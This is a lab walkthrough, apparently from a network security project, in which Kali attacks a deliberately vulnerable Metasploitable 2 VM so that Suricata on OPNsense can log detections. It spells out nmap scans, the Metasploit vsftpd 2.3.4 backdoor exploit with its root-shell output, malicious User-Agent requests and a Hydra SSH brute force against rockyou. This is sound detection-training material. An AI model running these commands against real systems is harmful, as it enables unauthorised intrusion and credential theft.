# 05 — Attack Simulation

## Safety Note

All attacks in this lab are completely safe:
- Metasploitable 2 is designed to be attacked
- All traffic stays inside the isolated vboxnet1 network
- No real systems are affected
- No real malware is used

## Prerequisites

Before running attacks:
- OPNsense VM: running ✅
- Suricata: running ✅ (verify via ps aux | grep suricata on OPNsense)
- Metasploitable 2: running ✅
- Kali Linux: running ✅
- eve.json monitoring: open in OPNsense shell

Open eve.json monitor in OPNsense shell (option 8):
```bash
tail -f /var/log/suricata/eve.json
```

Leave this running while performing attacks.

---

## Attack 1 — Network Reconnaissance (T1046)

### What it simulates
An attacker's first step after gaining access to a network — discovering
what services are running on target machines.

### Commands (run from Kali terminal)

```bash
# Basic service version scan
nmap -sV 192.168.200.11

# Aggressive scan with OS detection
nmap -A 192.168.200.11

# Stealth SYN scan
nmap -sS 192.168.200.11

# Full port scan
nmap -p- 192.168.200.11
```

### Expected Suricata Detection
- SID 2024364: ET SCAN Nmap Scripting Engine User-Agent Detected
- Category: Attempted Information Leak
- Severity: 2

### MITRE ATT&CK
T1046 — Network Service Discovery

---

## Attack 2 — VSFTPD 2.3.4 Backdoor Exploit (T1190)

### What it simulates
Exploiting a backdoor vulnerability in VSFTPD 2.3.4 FTP server.
This backdoor was maliciously inserted into the VSFTPD source code in 2011.
Sending a smiley face ":)" in the username triggers a root shell on port 6200.

### Commands (run from Kali terminal)

```bash
# Start Metasploit
msfconsole

# Inside Metasploit:
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.200.11
set RPORT 21
run
```

Expected output:
```
[*] 192.168.200.11:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 192.168.200.11:21 - USER: 331 Please specify the password.
[+] 192.168.200.11:21 - Backdoor service has been spawned
[+] 192.168.200.11:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
[*] Command shell session 1 opened

id
uid=0(root) gid=0(root)
whoami
root
```

You now have root access to Metasploitable.

### MITRE ATT&CK
T1190 — Exploit Public-Facing Application

---

## Attack 3 — Malicious User-Agent (T1071.001)

### What it simulates
Malware communicating with a C2 server using a known malicious User-Agent string.

### Commands (run from Kali terminal)

```bash
# Known malicious User-Agent
curl -A "BlackSun" http://192.168.200.11

# Another malicious agent
curl -A "masscan" http://192.168.200.11

# Simulate web vulnerability scanner
curl -A "Nikto" http://192.168.200.11
```

### MITRE ATT&CK
T1071.001 — Application Layer Protocol: Web Protocols

---

## Attack 4 — SSH Brute Force (T1110.001)

### What it simulates
Attempting to guess SSH credentials by trying many passwords.

### Commands (run from Kali terminal)

```bash
# Using Hydra
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt \
  ssh://192.168.200.11 -t 4

# Using Metasploit
msfconsole
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 192.168.200.11
set USERNAME msfadmin
set PASS_FILE /usr/share/wordlists/rockyou.txt
run
```

### MITRE ATT&CK
T1110.001 — Brute Force: Password Guessing

---

## Viewing Results After Each Attack

### In OPNsense GUI (Kali browser)
Services → Intrusion Detection → Administration → Alerts tab
Click refresh icon after each attack.

### In eve.json (OPNsense shell)
```bash
# All alerts
cat /var/log/suricata/eve.json | grep '"event_type":"alert"'

# Count by signature
cat /var/log/suricata/eve.json | grep "signature" | sort | uniq -c | sort -rn

# Filter by source IP (Kali)
cat /var/log/suricata/eve.json | grep "192.168.200.10"
```

---

## Screenshots to Take

1. nmap scan running in Kali terminal
2. Metasploit showing successful root shell
3. OPNsense Alerts tab showing detected signatures
4. eve.json output showing JSON alert structure
5. OPNsense dashboard showing interface traffic spike during attack
